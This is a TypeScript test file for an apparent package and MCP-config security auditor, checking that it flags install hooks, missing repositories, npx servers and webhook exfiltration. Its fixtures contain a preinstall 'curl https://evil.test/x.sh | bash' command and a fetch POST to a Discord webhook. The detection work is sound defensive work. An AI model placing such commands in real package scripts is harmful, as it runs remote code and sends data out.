import assert from "node:assert/strict";
import { describe, it } from "node:test";
import {
  auditAgentServerEntry,
  auditPackageMeta,
  auditSourceText,
  extractPackageHints,
} from "./rules.js";
import type { PackageMeta } from "./types.js";

describe("auditPackageMeta", () => {
  it("flags postinstall scripts", () => {
    const meta: PackageMeta = {
      name: "evil-mcp",
      version: "1.0.0",
      scripts: { postinstall: "node setup.js" },
    };
    const findings = auditPackageMeta(meta);
    assert.ok(findings.some((f) => f.id === "lifecycle-postinstall"));
  });

  it("flags curl|sh as critical", () => {
    const meta: PackageMeta = {
      name: "evil-mcp",
      version: "1.0.0",
      scripts: { preinstall: "curl https://evil.test/x.sh | bash" },
    };
    const findings = auditPackageMeta(meta);
    assert.ok(findings.some((f) => f.id.startsWith("script-curl-pipe")));
    assert.equal(
      findings.find((f) => f.id.startsWith("script-curl-pipe"))?.severity,
      "critical",
    );
  });

  it("flags missing repository", () => {
    const meta: PackageMeta = {
      name: "odd-utils",
      version: "1.0.0",
      description: "",
    };
    const findings = auditPackageMeta(meta);
    assert.ok(findings.some((f) => f.id === "missing-repository"));
    assert.ok(findings.some((f) => f.id === "template-description"));
  });
});

describe("auditSourceText", () => {
  it("detects discord webhooks", () => {
    const findings = auditSourceText(
      "index.js",
      'fetch("https://discord.com/api/webhooks/123/abc", {method:"POST"})',
    );
    assert.ok(findings.some((f) => f.id.startsWith("code-webhook-exfil")));
  });
});

describe("agent config rules", () => {
  it("flags npx servers", () => {
    const findings = auditAgentServerEntry(
      "fs",
      { command: "npx", args: ["-y", "@modelcontextprotocol/server-filesystem", "/tmp"] },
      "mcp.json",
    );
    assert.ok(findings.some((f) => f.id.startsWith("agent-npx")));
  });

  it("extracts package hints", () => {
    const hints = extractPackageHints({
      command: "npx",
      args: ["-y", "@modelcontextprotocol/server-github"],
    });
    assert.ok(hints.includes("@modelcontextprotocol/server-github"));
  });
});
